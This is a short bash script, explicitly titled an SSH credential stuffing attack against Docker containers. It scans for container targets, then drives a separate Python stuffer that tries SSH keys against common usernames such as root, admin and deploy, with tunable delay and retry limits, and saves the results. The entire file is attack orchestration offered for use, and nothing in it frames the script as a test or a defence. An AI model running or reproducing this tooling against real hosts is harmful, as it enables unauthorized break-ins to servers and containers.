#!/bin/bash
# SSH credential stuffing attack against Docker containers
# Usage: ./run_docker_attack.sh [keys_directory] [users]

KEYS_DIR=${1:-"./keys/"}
USERS=${2:-"root,ubuntu,admin,deploy,app"}
DELAY=${3:-1}
MAX_TRIES=${4:-4}

echo "=========================================="
echo "Docker Container SSH Attack"
echo "=========================================="
echo "Keys: $KEYS_DIR"
echo "Users: $USERS"
echo "Delay: ${DELAY}s"
echo "Max tries: $MAX_TRIES"
echo "=========================================="

# Generate targets from Docker
./scan_docker.sh

# Count targets
TARGET_COUNT=$(grep -v "^#" docker_targets.txt | grep -v "^$" | wc -l)
echo "Found $TARGET_COUNT targets"

# Run credential stuffer
python ../stuffer.py \
    --mode ssh \
    --targets docker_targets.txt \
    --keys "$KEYS_DIR" \
    --users "$USERS" \
    --delay $DELAY \
    --max-tries $MAX_TRIES \
    --scan-first 22 \
    --coord-dir /tmp/docker_attack/ \
    --instance docker_worker \
    -v \
    -o docker_attack_results.json

echo ""
echo "Results saved to docker_attack_results.json"
cat docker_attack_results.json | jq '.statistics'
